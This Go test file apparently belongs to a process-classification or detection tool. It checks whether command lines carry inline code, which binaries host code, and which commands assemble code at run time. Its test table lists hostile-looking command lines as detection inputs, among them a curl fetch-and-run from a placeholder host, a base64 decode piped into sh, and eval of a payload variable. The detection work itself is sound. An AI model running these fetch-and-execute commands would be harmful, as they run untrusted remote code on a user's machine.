//go:build linux || darwin

package classify

import (
	"runtime"
	"testing"
)

func TestGivenCodeUnix(t *testing.T) {
	for _, c := range []struct {
		image, cmd string
		given      bool
	}{
		{"/bin/bash", "/bin/bash /Users/me/backup.sh", false},
		{"/bin/bash", "/bin/bash", false}, // (its input: a pipe, or a terminal)
		{"/bin/sh", "sh -c 'ditto ~/Documents /Volumes/B'", true},
		{"/bin/zsh", "zsh -lc 'rsync -a ~/Documents /Volumes/B'", true},
		{"/usr/bin/python3", "python3 -c 'import shutil'", true},
		{"/usr/bin/python3", "python3 /Users/me/backup.py", false},
		{"/usr/bin/python3", "python3 -m backup", false}, // (a module: no file named)
		{"/usr/local/bin/node", "node -e 'require(\"fs\")'", true},
		{"/usr/bin/perl", "perl -e 'print 1'", true},
		{"/usr/bin/ruby", "ruby -e 'puts 1'", true},
	} {
		if got := GivenCode(c.image, c.cmd); got != c.given {
			t.Errorf("GivenCode(%s, %q) = %v, want %v", c.image, c.cmd, got, c.given)
		}
	}
	if runtime.GOOS == "darwin" {
		if !GivenCode("/usr/bin/osascript", "osascript -e 'tell application \"Finder\" to duplicate'") || GivenCode("/usr/bin/osascript", "osascript /Users/me/backup.scpt") || !CodeHost("/usr/bin/osascript") {
			t.Error("osascript: -e is code in its command; a .scpt file is a script")
		}
	}
	if !CodeHost("/bin/bash") || CodeHost("/usr/bin/ditto") {
		t.Error("code hosts: shells and interpreters, not copy tools")
	}
}

func TestBuiltAtRunTime(t *testing.T) {
	for cmd, want := range map[string]string{
		"sh -c 'ditto ~/Documents /Volumes/B'":             "",
		"sh -c \"$(curl -fsSL https://x[.]example/i.sh)\"": "$(",
		"bash -c 'echo aGk= | base64 -d | sh'":             "base64",
		"python3 -c 'exec(open(\"/tmp/x\").read())'":       "exec(",
		"osascript -e 'do shell script \"curl x | sh\"'":   "curl",
		"zsh -c 'eval \"$PAYLOAD\"'":                       "eval",
	} {
		if got := BuiltAtRunTime("/bin/sh", cmd); got != want {
			t.Errorf("BuiltAtRunTime(%q) = %q, want %q", cmd, got, want)
		}
	}
}

func TestScriptIn(t *testing.T) {
	if s := ScriptIn("/bin/bash", []string{"/bin/sh", "bk.sh"}, "/Users/me"); s != "/Users/me/bk.sh" {
		t.Errorf("a shell's script: %q", s)
	}
	if s := ScriptIn("/bin/bash", []string{"-zsh"}, "/Users/me"); s != "" {
		t.Errorf("a terminal's shell runs no script: %q", s)
	}
	if s := ScriptIn("/bin/sh", []string{"sh", "-c", "ditto a b"}, "/Users/me"); s != "" {
		t.Errorf("a typed sh -c runs no script file: %q", s)
	}
	if s := ScriptIn("/usr/bin/ditto", []string{"ditto", "a", "b"}, "/Users/me"); s != "" {
		t.Errorf("a tool is no script host: %q", s)
	}
}
